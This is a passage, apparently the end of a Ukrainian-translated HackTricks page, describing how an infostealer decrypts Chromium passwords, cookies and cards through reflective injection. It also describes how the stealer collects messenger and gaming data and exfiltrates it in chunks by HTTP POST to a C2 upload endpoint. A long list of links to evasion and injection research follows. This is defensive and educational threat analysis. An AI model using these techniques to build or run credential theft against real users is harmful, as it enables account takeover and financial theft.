- Основна DLL/EXE містить вбудований помічник для роботи з обліковими даними Chromium: його або записують на диск, або вручну відображають у пам’яті; у безфайловому режимі він самостійно розв’язує імпорти й релокації, тож артефакти помічника не записуються.
- Цей помічник зберігає DLL другого етапу, двічі зашифровану ChaCha20 (два 32-байтові ключі й 12-байтові номери). Після обох проходів він рефлексивно завантажує двійковий блок (без `LoadLibrary`) і викликає експортовані функції `ChromeElevator_Initialize/ProcessAllBrowsers/Cleanup`, похідні від [ChromElevator](https://github.com/xaitax/Chrome-App-Bound-Encryption-Decryption).<sup>[[25]](#references)</sup>
- Процедури ChromElevator за допомогою рефлексивного спустошення процесу з прямими системними викликами впроваджують код у запущений браузер Chromium, успадковують ключі AppBound Encryption і розшифровують паролі, файли cookie та дані кредитних карток безпосередньо з баз даних SQLite, попри посилений захист ABE.


### <span class="translation-source-anchor" id="modular-in-memory-collection--chunked-http-exfil"></span>Модульний збір даних у пам’яті та ексфільтрація через HTTP частинами

- `create_memory_based_log` перебирає глобальну таблицю покажчиків на функції `memory_generators` і створює окремий потік для кожного ввімкненого модуля (Telegram, Discord, Steam, знімки екрана, документи, розширення браузера тощо). Кожен потік записує результати у спільні буфери та повідомляє кількість файлів після вікна очікування на завершення потоків тривалістю приблизно 45 с.
- Після завершення всі дані архівуються за допомогою статично скомпонованої бібліотеки `miniz` у файл `%TEMP%\\Log.zip`. Потім `ThreadPayload1` чекає 15 с і передає архів частинами по 10 МБ через HTTP POST на `http://<C2>:6767/upload`, імітувавши межу `multipart/form-data` браузера (`----WebKitFormBoundary***`). Кожна частина містить `User-Agent: upload`, `auth: <build_id>`, необов’язковий `w: <campaign_tag>`, а до останньої додається `complete: true`, щоб сервер C2 знав, що збирання завершено.

## <span class="translation-source-anchor" id="references"></span>Джерела

- [1] [Передові методи ухилення: точкове підміщення модулів](https://medium.com/@toneillcodes/advanced-evasion-tradecraft-precision-module-stomping-b51feb0978fe)
- [2] [toneillcodes/windows-process-injection](https://github.com/toneillcodes/windows-process-injection)
- [3] [Crystal Kit — блог](https://rastamouse.me/crystal-kit/)
- [4] [rasta-mouse/Crystal-Kit](https://github.com/rasta-mouse/Crystal-Kit)
- [5] [Elastic — Стек викликів: більше жодних поблажок для шкідливого ПЗ](https://www.elastic.co/security-labs/call-stacks-no-more-free-passes-for-malware)
- [6] [Crystal Palace — документація](https://tradecraftgarden.org/docs.html)
- [7] [simplehook — приклад](https://tradecraftgarden.org/simplehook.html)
- [8] [stackcutting — приклад](https://tradecraftgarden.org/stackcutting.html)
- [9] [Draugr — підміна стека викликів у PIC](https://github.com/NtDallas/Draugr)
- [10] [Unit42 — Новий ланцюжок зараження та обфускація на основі ConfuserEx у викрадачі даних DarkCloud](https://unit42.paloaltonetworks.com/new-darkcloud-stealer-infection-chain/)
- [11] [Synacktiv — Чи варто довіряти нульовій довірі? Обхід перевірок стану пристрою Zscaler](https://www.synacktiv.com/en/publications/should-you-trust-your-zero-trust-bypassing-zscaler-posture-checks.html)
- [12] [Check Point Research — До ToolShell: аналіз попередніх операцій Storm-2603 із застосуванням програм-вимагачів](https://research.checkpoint.com/2025/before-toolshell-exploring-storm-2603s-previous-ransomware-operations/)
- [13] [Hexacorn — DLL ForwardSideLoading: зловживання переспрямованими експортами](https://www.hexacorn.com/blog/2025/08/19/dll-forwardsideloading/)
- [14] [Перелік переспрямованих експортів Windows 11 (apis_fwd.txt)](https://hexacorn.com/d/apis_fwd.txt)
- [15] [Microsoft Learn — Порядок пошуку бібліотек динамічного компонування](https://learn.microsoft.com/en-us/windows/win32/dlls/dynamic-link-library-search-order)
- [16] [Microsoft Learn — Безпека процесів і права доступу](https://learn.microsoft.com/en-us/windows/win32/procthread/process-security-and-access-rights)
- [17] [Microsoft — Довідник EKU (MS-PPSEC)](https://learn.microsoft.com/openspecs/windows_protocols/ms-ppsec/651a90f3-e1f5-4087-8503-40d804429a88)
- [18] [Sysinternals — Process Monitor](https://learn.microsoft.com/sysinternals/downloads/procmon)
- [19] [Засіб запуску CreateProcessAsPPL](https://github.com/2x7EQ13/CreateProcessAsPPL)
- [20] [Zero Salarium — протидія EDR за підтримки Protected Process Light (PPL)](https://www.zerosalarium.com/2025/08/countering-edrs-with-backing-of-ppl-protection.html)
- [21] [Zero Salarium — пробиття захисної оболонки Windows Defender за допомогою перенаправлення папок](https://www.zerosalarium.com/2025/09/Break-Protective-Shell-Windows-Defender-Folder-Redirect-Technique-Symlink.html)
- [22] [Microsoft — довідник команди mklink](https://learn.microsoft.com/windows-server/administration/windows-commands/mklink)
- [23] [Check Point Research — За завісою Pure: від RAT до конструктора й розробника](https://research.checkpoint.com/2025/under-the-pure-curtain-from-rat-to-builder-to-coder/)
- [24] [Rapid7 — SantaStealer уже в дорозі: нова амбітна програма для викрадення даних](https://www.rapid7.com/blog/post/tr-santastealer-is-coming-to-town-a-new-ambitious-infostealer-advertised-on-underground-forums)
- [25] [ChromElevator — розшифрування шифрування Chrome App Bound](https://github.com/xaitax/Chrome-App-Bound-Encryption-Decryption)
- [26] [Check Point Research — GachiLoader: протидія шкідливому ПЗ на Node.js за допомогою трасування API](https://research.checkpoint.com/2025/gachiloader-node-js-malware-with-api-tracing/)
- [27] [Спляча красуня: приспати Adaptix за допомогою Crystal Palace](https://maorsabag.github.io/posts/adaptix-stealthpalace/sleeping-beauty/)
- [28] [SensePost — отруєння параметрів процесу](https://sensepost.com/blog/2026/process-parameter-poisoning/)
- [29] [Orange Cyberdefense — p3-loader](https://github.com/Orange-Cyberdefense/p3-loader)
- [30] [Спляча красуня II: CFG, CET і підміна стека](https://maorsabag.github.io/posts/adaptix-stealthpalace/sleeping-beauty-ii)
- [31] [Обфускація сну Ekko](https://github.com/Cracked5pider/Ekko)
- [32] [SysWhispers4 — GitHub](https://github.com/JoasASantos/SysWhispers4)
- [33] [blog.xpnsec.com — приховування Dotnet Etw](https://blog.xpnsec.com/hiding-your-dotnet-etw)
- [34] [repnz/etw-providers-docs](https://github.com/repnz/etw-providers-docs)
- [35] [trustedsec.com — зловживання Chrome Remote Desktop під час операцій Red Team: практичний посібник](https://trustedsec.com/blog/abusing-chrome-remote-desktop-on-red-team-operations-a-practical-guide)
- [36] [Check Point Research — BTR Reforged: перетворення драйвера усунення загроз Defender на примітив для операцій із ядром](https://research.checkpoint.com/2026/btr-reforged-weaponizing-defenders-remediation-driver-as-a-kernel-operation-primitive/)
- [37] [Dump-GUY — BTR_CLI](https://github.com/Dump-GUY/BTR_CLI)
- [38] [Супровідний код MDSec для Function Peekaboo](https://github.com/mdsecactivebreach/functionpeekaboo)
- [39] [MDSec — Function Peekaboo: створення функцій із самостійним маскуванням за допомогою LLVM](https://mdsec.co.uk/2025/10/function-peekaboo-crafting-self-masking-functions-using-llvm/)
- [40] [Microsoft Learn — VirtualProtect](https://learn.microsoft.com/en-us/windows/win32/api/memoryapi/nf-memoryapi-virtualprotect)
- [41] [TwoSevenOneT — вихідний код InjectSetConsole](https://github.com/TwoSevenOneT/InjectSetConsole)
- [42] [Microsoft Learn — функція CreatePipe](https://learn.microsoft.com/en-us/windows/win32/api/namedpipeapi/nf-namedpipeapi-createpipe)
- [43] [Microsoft Learn — створення дочірнього процесу з перенаправленням введення та виведення](https://learn.microsoft.com/en-us/windows/win32/procthread/creating-a-child-process-with-redirected-input-and-output)
- [44] [Praetorian — GhostPack Necromancy: перекування інструментів C# за допомогою WasmForge](https://praetorian.com/blog/wasmforge-csharp-ghostpack-edr-evasion)
- [45] [WasmForge — компіляція проєктів C# / .NET](https://github.com/praetorian-inc/wasmforge/blob/main/docs/CSHARP.md)
- [46] [Доказ концепції та вихідний код DLLParty](https://github.com/epersic/DLLParty)
- [47] [DLLParty — зловживання внутрішніми механізмами пулу потоків для впровадження DLL без shellcode](https://medium.com/@persic.eno/dllparty-abusing-thread-pool-internals-for-shellcodeless-dll-injection-7c84106f7745)
- [48] [Набір даних для бенчмарку EMBER2024 та інструментарій thrember](https://github.com/FutureComputing4AI/EMBER2024)
- [49] [Використання EMBER2024 для оцінювання імплантів red team](https://mez0.cc/posts/evaluating-implants-with-ember/)
- [50] [MSec Operations — обхід виявлення на основі машинного навчання](https://msecops.de/blog/posts/ml-evasion/)
- [51] [Kaspersky Securelist — фреймворк завантаження .NET на основі XAML NetamLoader](https://securelist.com/netamloader/121676)
- [52] [Microsoft Learn — перелічуваний тип AMSI_RESULT](https://learn.microsoft.com/en-us/windows/win32/api/amsi/ne-amsi-amsi_result)
- [53] [Microsoft Learn — метод IAntimalware::Scan](https://learn.microsoft.com/en-us/windows/win32/api/amsi/nf-amsi-iantimalware-scan)
- [54] [Zscaler ThreatLabz — технічний аналіз 2CLoader](https://zscaler.com/blogs/security-research/2cloader-new-malware-loader-delivering-vidar-and-remus)
- [55] [Огляд tprtdll-Injection та перелік експортованих функцій](https://github.com/ivancabrera02/tprtdll-Injection/blob/main/README.md)
- [56] [PoC самовпровадження Trusted-twin](https://github.com/ivancabrera02/tprtdll-Injection/blob/main/trustedtwin_self.cpp)
- [57] [PoC міжпроцесного впровадження Trusted-twin](https://github.com/ivancabrera02/tprtdll-Injection/blob/main/trustedtwin_cross.cpp)
- [58] [Дослідження приховування вмісту в блоці сценарію](https://www.mdpi.com/2624-800X/4/2/8)
- [59] [PoC для контрабанди ScriptBlock у PowerShell від BC-SECURITY](https://github.com/BC-SECURITY/ScriptBlock-Smuggling/blob/main/ScriptBlockSmuggling.ps1)
- [60] [опис контрабанди ScriptBlock від iPurple](https://ipurple.team/2026/11/11/scriptblock-smuggling/)

{{#include ../banners/hacktricks-training.md}}
